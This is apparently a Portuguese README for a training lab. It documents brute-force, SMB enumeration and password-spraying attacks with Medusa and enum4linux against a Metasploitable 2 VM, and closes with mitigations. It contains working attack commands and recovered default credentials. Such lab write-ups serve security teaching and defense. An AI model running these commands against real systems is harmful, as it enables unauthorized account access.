# 🛡️ Simulação de Ataques de Força Bruta e Password Spraying com Medusa

Este repositório documenta a resolução do desafio prático de Cibersegurança da **DIO**, realizado em um ambiente de laboratório totalmente controlado e isolado. O objetivo é demonstrar a execução de ataques de força bruta (FTP e formulário Web/DVWA), enumeração SMB e *password spraying*, bem como propor medidas de mitigação eficazes para cada cenário.

> **⚠️ Aviso Legal:** Todos os testes aqui documentados foram executados exclusivamente em máquinas virtuais locais e em uma rede isolada (*Host-Only*). O uso dessas técnicas contra sistemas sem autorização prévia e expressa é ilegal.

---

## 🏗️ 1. Arquitetura do Laboratório

O ambiente foi configurado utilizando o **Oracle VirtualBox** com rede interna isolada (*Host-Only*):

| Máquina Virtual | Função | Endereço IP |
| :--- | :--- | :--- |
| **Kali Linux** | Atacante / Auditoria | Rede `192.168.56.102/24` |
| **Metasploitable 2** | Alvo Vulnerável | `192.168.56.101/24` |

---

## 📋 2. Criação das Wordlists

Para os testes iniciais de força bruta em FTP e HTTP, foram criadas listas simples de usuários e senhas diretamente no terminal do Kali Linux:


echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt


Para o cenário de *Password Spraying* no serviço SMB (com base na enumeração prévia), foram criadas listas específicas:


echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nwelcome\nmsfadmin" > senhas_spray.txt

---

# 3. Execução dos Testes

# 3.1. Força Bruta no Serviço FTP
Utilizamos o **Medusa v2.3** apontando para o módulo `ftp` com 6 *threads* paralelas (`-t 6`):


medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

* **Resultado:** Credencial válida encontrada com sucesso:
  * `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

---

# 3.2. Ataque a Formulário Web (DVWA / HTTP)
Antes da execução do ataque, a página de login (`http://192.168.56.101/dvwa/login.php`) foi inspecionada via **DevTools (aba Network)** para mapear a requisição `POST` enviada pelo formulário.

Em seguida, foi executado o Medusa utilizando o módulo `http`:


medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password+^pass^&Login=Login' \
  -m 'FAIL=Login failed' -t 6

* **Análise Técnica dos Resultados:**
  * Durante a execução, o Medusa exibiu avisos `WARNING: Invalid method: PAGE.` / `FORM.` / `FAIL=Login failed.` e reportou múltiplos `[SUCCESS]` (falsos positivos).
  * Apesar dos falsos positivos na automação inicial, a inspeção e validação manual permitiram o acesso ao painel administrativo do DVWA com sucesso.

---

# 3.3. Enumeração SMB com `enum4linux`
Para mapear usuários, compartilhamentos e políticas de senha no serviço Samba, executamos o `enum4linux` salvando a saída em arquivo:


enum4linux -a 192.168.56.101 | tee enum4_output.txt

**Algumas descobertas da enumeração:**
* **Domínio / Workgroup:** `WORKGROUP`
* **Sessão Nula:** Permitida, expondo informações sensíveis sem autenticação.
* **Versão do Serviço:** `Samba 3.0.20-Debian` (versão legada e vulnerável).
* **Política de Senhas:** Complexidade desabilitada
* **Usuários Enumerados:** `root`, `msfadmin`, `user`, `service`, `postgres`, `tomcat55`, `ftp`, `proftpd`, entre outros.

---

# 3.4. Password Spraying em SMB
Com os usuários válidos obtidos na enumeração (`user`, `msfadmin`, `service`), foi simulado um ataque silencioso/controlado de *Password Spraying* utilizando o módulo `smbnt` do Medusa com menos *threads* (`-t 2`):


medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T50


* **Resultado:**
  * User e password localizados: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin

# Validação de Acesso com `smbclient`
Para confirmar a credencial descoberta e listar os compartilhamentos autenticados:


smbclient -L //192.168.56.101 -U msfadmin

A validação confirmou o acesso autenticado ao servidor, revelando também o diretório `msfadmin`.

---

# 🛡️ 4. Medidas de Mitigação

| Serviço / Vetor | Vulnerabilidade Explorada | Recomendações de Mitigação |

| Senhas fracas/padrão e ausência de bloqueio.
• Implementar política de senhas fortes (comprimento mínimo, complexidade e troca de senhas padrão).
• Habilitar **Autenticação Multifator (MFA)**.
• Configurar *Account Lockout* e *Rate Limiting*.

| **FTP** | Tráfego em texto claro e tentativas ilimitadas de login.
• Substituir FTP por protocolos seguros como **SFTP** ou **FTPS**.
• Restringir o acesso por firewall/IP e monitorar logs de autenticação.

| **Web (DVWA / PHP)** | Formulário sem proteção contra automação e requisições em HTTP simples
• Implementar **CAPTCHA** e *throttling* após tentativas falhas.
• Empregar um **WAF (Web Application Firewall)** para bloquear padrões de força bruta.

| **SMB (Samba)** | Sessão nula habilitada, versão desatualizada e exposição de usuários/compartilhamentos.
• Desabilitar sessões anônimas/nulas
• Atualizar o Samba e desativar o protocolo legado **SMBv1**.
• Aplicar o princípio do menor privilégio nas permissões de compartilhamento.
